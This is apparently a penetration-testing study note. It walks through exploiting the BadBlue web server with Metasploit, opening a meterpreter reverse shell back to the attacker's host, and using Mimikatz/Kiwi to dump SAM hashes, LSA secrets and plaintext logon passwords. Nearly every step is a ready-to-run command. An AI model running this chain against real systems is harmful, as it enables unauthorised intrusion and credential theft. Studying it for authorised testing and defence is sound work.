# Dumping Hashes With Mimikatz

## Mimikatz

* [**`Mimikatz`**](https://github.com/gentilkiwi/mimikatz) is a Windows post-exploitation tool written by Benjamin Delpy ([@gentilkiwi](https://github.com/gentilkiwi)). It allows for the extraction of clear-text passwords, hashes and Kerberos tickets from memory.
* The *SAM (Security Account Manager)* database, is a database file on Windows systems that stores hashed user passwords.
* Mimikatz can be used to extract hashes from the lsass.exe process memory where hashes are cached.
* We can utilize the pre-compiled mimikatz executable, alternatively, if we have access to a meterpreter session on a Windows target, we can utilize the inbuilt meterpreter extension Kiwi.

## Attack Flow for Dumping Hashes With Mimikatz - Exploiting BadBlue

### 1. **Initial Reconnaissance**

**Objective:** Identify vulnerable services running on the target server.

**Tool:** `nmap`

**Command:**

```bash
nmap -sV -p 80 <target_ip>
```

**Description:** Scan port 80 to find the BadBlue service running on the server.

### 2. **Exploit BadBlue Vulnerability**

**Objective:** Exploit the vulnerability in the BadBlue service.

**Tool:** `msfconsole`

**Module:** `badblue_passthru`

**Commands:**

```bash
use exploit/windows/http/badblue_passthru
set RHOST <target_ip>
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <your_ip>
exploit
```

**Description:** Use the `badblue_passthru` module to exploit the BadBlue vulnerability and gain initial access.

### 3. **Shell Migration**

**Objective:** Migrate from a 32-bit process to a 64-bit process for better stability and functionality.

**Tool:** `meterpreter`

**Command:**

```bash
meterpreter > migrate -f 64
```

**Description:** Migrate the Meterpreter session to a 64-bit process.

### 4. **Load Mimikatz and Extract Credentials**

**Objective:** Use Mimikatz to gather credentials from the compromised server.

**Tool:** `Mimikatz`

**Commands:**

**Load Mimikatz:**

```bash
meterpreter > load kiwi
```

**Retrieve All Credentials:**

```bash
meterpreter > mimikatz_cmd -c "creds_all"
```

**Dump SAM Database:**

```bash
meterpreter > mimikatz_cmd -c "lsa_dump_sam"
```

**Dump Secrets:**

```bash
meterpreter > mimikatz_cmd -c "lsa_dump_secrets"
```

**Description:** Use Mimikatz to extract stored passwords, hashes, and secrets from the system.

### 5. **Upload Mimikatz (If Not Already Present)**

**Objective:** If Mimikatz is not on the target system, upload it.

**Tool:** `meterpreter`

**Command:**

{% code overflow="wrap" %}

```bash
meterpreter > upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
```

{% endcode %}

**Description:** Upload the Mimikatz executable to the victim server.

### 6. **Check User Privileges**

**Objective:** Assess the level of access on the target system.

**Tool:** `Mimikatz`

**Commands:**

```bash
mimikatz.exe > privilege::debug
```

**Description:** Check for debugging privileges.

### 7. **Dump Password Hashes**

**Objective:** Extract password hashes from the system.

**Tool:** `Mimikatz`

**Command:**

```bash
mimikatz.exe > lsadump::sam
```

**Description:** Dump user password hashes from the SAM database.

### 8. **Extract Plaintext Passwords**

**Objective:** Retrieve plaintext passwords from memory.

**Tool:** `Mimikatz`

**Command:**

```bash
mimikatz.exe > sekurlsa::logonpasswords
```

**Description:** Extract plaintext passwords from LSASS process memory.

### 9. **Additional Commands**

**To Dump Password Hashes:**

```bash
mimikatz.exe > hashdump
```

**Description:** Extract password hashes from the system.


